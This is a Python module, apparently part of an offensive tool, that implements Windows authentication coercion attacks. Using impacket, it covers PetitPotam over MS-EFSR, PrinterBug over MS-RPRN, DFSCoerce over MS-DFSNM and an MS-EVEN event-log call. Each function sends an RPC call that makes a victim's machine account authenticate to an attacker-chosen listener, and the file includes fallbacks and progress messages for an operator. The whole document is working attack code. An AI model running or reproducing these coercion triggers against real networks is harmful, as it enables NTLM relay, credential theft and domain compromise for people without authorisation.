"""Authentication coercion: ask a host to authenticate to an address we choose.

Each method calls one remote procedure whose argument is a UNC path. The victim resolves
that path, which makes its machine account authenticate to the listener. The call itself
almost always returns an error, because the path is not a share the victim can use; that
error is expected and is not evidence that the coercion failed. The only reliable signal
is whether an authentication arrives at the listener.

impacket 0.13 ships MS-RPRN and MS-EVEN, so PrinterBug and the event-log call use them
directly. MS-EFSR (PetitPotam) and MS-DFSNM (DFSCoerce) are not in impacket, so the two
calls used here are declared below.
"""

from __future__ import annotations

from collections.abc import Callable
from contextlib import suppress
from dataclasses import dataclass

from impacket.dcerpc.v5 import even, rprn
from impacket.dcerpc.v5.dtypes import NULL, ULONG, WSTR
from impacket.dcerpc.v5.ndr import NDRCALL
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.uuid import uuidtup_to_bin

from ce2t.exceptions import ConfigurationError
from ce2t.transport.rpc_worker import error_text, smb_rpc

EFSR_PIPES = (r"\efsrpc", r"\lsarpc")
EFSR_INTERFACES = {
    # MS-EFSR 2.1: the dedicated endpoint, then the one exposed through lsarpc.
    r"\efsrpc": uuidtup_to_bin(("df1941c5-fe89-4e79-bf10-463657acf44d", "1.0")),
    r"\lsarpc": uuidtup_to_bin(("c681d488-d850-11d0-8c52-00c04fd90f7e", "1.0")),
}
DFSNM_PIPE = r"\netdfs"
DFSNM_INTERFACE = uuidtup_to_bin(("4fc742e0-4a10-11cf-8273-00aa004ae673", "3.0"))
SPOOLSS_PIPE = r"\spoolss"
EVEN_PIPE = r"\eventlog"
METHODS = ("petitpotam", "printerbug", "dfscoerce", "mseven")


class DCERPCSessionError(DCERPCException):  # type: ignore[misc]
    """Looked up by name in this module by impacket when a call returns an unmapped code."""


@dataclass(frozen=True, slots=True)
class CoercionAttempt:
    """One attempt. `dispatched` means the call reached the victim's interface."""

    method: str
    dispatched: bool
    detail: str


class EfsRpcOpenFileRaw(NDRCALL):  # type: ignore[misc]
    """MS-EFSR 3.1.4.2.1 EfsRpcOpenFileRaw; the victim opens the named path."""

    opnum = 0
    structure = (("FileName", WSTR), ("Flags", ULONG))


class EfsRpcOpenFileRawResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


class NetrDfsRemoveStdRoot(NDRCALL):  # type: ignore[misc]
    """MS-DFSNM 3.1.4.1.13 NetrDfsRemoveStdRoot; the victim contacts the named server."""

    opnum = 13
    structure = (("ServerName", WSTR), ("RootShare", WSTR), ("ApiFlags", ULONG))


class NetrDfsRemoveStdRootResponse(NDRCALL):  # type: ignore[misc]
    structure = ()


def coerce(
    payload: dict[str, str],
    listener: str,
    *,
    methods: tuple[str, ...] = METHODS,
    stop: Callable[[], bool] = lambda: False,
    announce: Callable[[str], None] = lambda _: None,
) -> tuple[CoercionAttempt, ...]:
    """Try each method against the victim until one authentication arrives or all are spent.

    announce is called with a readable line before and after each attempt, so an operator
    watching a long wait can see which method is being tried and how it answered.
    """
    unknown = [name for name in methods if name not in METHODS]
    if unknown:
        raise ConfigurationError(
            f"Unknown coercion method(s) {', '.join(unknown)}; choose from {', '.join(METHODS)}"
        )
    attempts: list[CoercionAttempt] = []
    for name in methods:
        if stop():
            break
        announce(f"Coercing with {name}")
        attempt = _TRIGGERS[name](payload, listener)
        state = "dispatched" if attempt.dispatched else "not dispatched"
        announce(f"{name}: {state} ({attempt.detail})")
        attempts.append(attempt)
    return tuple(attempts)


def petitpotam(payload: dict[str, str], listener: str) -> CoercionAttempt:
    """MS-EFSR: open a file on a UNC path, over the EFSRPC endpoint or through lsarpc."""
    details = []
    for pipe in EFSR_PIPES:
        request = EfsRpcOpenFileRaw()
        # A trailing NUL terminates the string the victim parses as a path.
        request["FileName"] = f"\\\\{listener}\\share\\file\\\x00"
        request["Flags"] = 0
        dispatched, detail = _call(payload, pipe, EFSR_INTERFACES[pipe], request)
        if dispatched:
            return CoercionAttempt("petitpotam", True, f"{pipe}: {detail}")
        details.append(f"{pipe}: {detail}")
    return CoercionAttempt("petitpotam", False, "; ".join(details))


def printerbug(payload: dict[str, str], listener: str) -> CoercionAttempt:
    """MS-RPRN: register for printer change notifications delivered to our address."""
    dce = None
    try:
        _, dce = smb_rpc(payload, SPOOLSS_PIPE)
        dce.connect()
        dce.bind(rprn.MSRPC_UUID_RPRN)
        handle = rprn.hRpcOpenPrinter(dce, f"\\\\{payload['address']}\x00")["pHandle"]
        request = rprn.RpcRemoteFindFirstPrinterChangeNotificationEx()
        request["hPrinter"] = handle
        request["fdwFlags"] = rprn.PRINTER_CHANGE_ADD_JOB
        request["pszLocalMachine"] = f"\\\\{listener}\x00"
        request["dwPrinterLocal"] = 0
        return CoercionAttempt("printerbug", True, _dispatch(dce, request))
    except Exception as exc:  # noqa: BLE001 - impacket raises broadly; the text is redacted
        return CoercionAttempt("printerbug", False, error_text("MS-RPRN coercion", exc))
    finally:
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()


def dfscoerce(payload: dict[str, str], listener: str) -> CoercionAttempt:
    """MS-DFSNM: remove a DFS root held by a server we name, which the victim contacts."""
    request = NetrDfsRemoveStdRoot()
    request["ServerName"] = f"{listener}\x00"
    request["RootShare"] = "share\x00"
    request["ApiFlags"] = 0
    dispatched, detail = _call(payload, DFSNM_PIPE, DFSNM_INTERFACE, request)
    return CoercionAttempt("dfscoerce", dispatched, detail)


def mseven(payload: dict[str, str], listener: str) -> CoercionAttempt:
    """MS-EVEN: open a backup event log on a UNC path, which the victim reads."""
    request = even.ElfrOpenBELW()
    request["UNCServerName"] = NULL
    # The NT object form of a UNC path, as the event log service expects a file name.
    request["BackupFileName"] = f"\\??\\UNC\\{listener}\\share\\file"
    request["MajorVersion"] = 1
    request["MinorVersion"] = 1
    dispatched, detail = _call(payload, EVEN_PIPE, even.MSRPC_UUID_EVEN, request)
    return CoercionAttempt("mseven", dispatched, detail)


def _call(
    payload: dict[str, str], pipe: str, interface: bytes, request: NDRCALL
) -> tuple[bool, str]:
    """Bind one pipe and send one call; an error reply still means the victim processed it."""
    dce = None
    try:
        _, dce = smb_rpc(payload, pipe)
        dce.connect()
        dce.bind(interface)
    except Exception as exc:  # noqa: BLE001 - impacket raises broadly; the text is redacted
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()
        return False, error_text(f"Binding {pipe}", exc)
    try:
        return True, _dispatch(dce, request)
    finally:
        with suppress(Exception):
            dce.disconnect()


def _dispatch(dce: object, request: NDRCALL) -> str:
    """Send the call and describe the reply, which is normally an error."""
    try:
        dce.request(request)  # type: ignore[attr-defined]
    except DCERPCException as exc:
        return f"call returned {error_text('the expected error', exc)}"
    except Exception as exc:  # noqa: BLE001 - the call is sent before the reply is parsed
        return f"call sent, reply unreadable ({type(exc).__name__})"
    return "call returned success"


_TRIGGERS: dict[str, Callable[[dict[str, str], str], CoercionAttempt]] = {
    "petitpotam": petitpotam,
    "printerbug": printerbug,
    "dfscoerce": dfscoerce,
    "mseven": mseven,
}
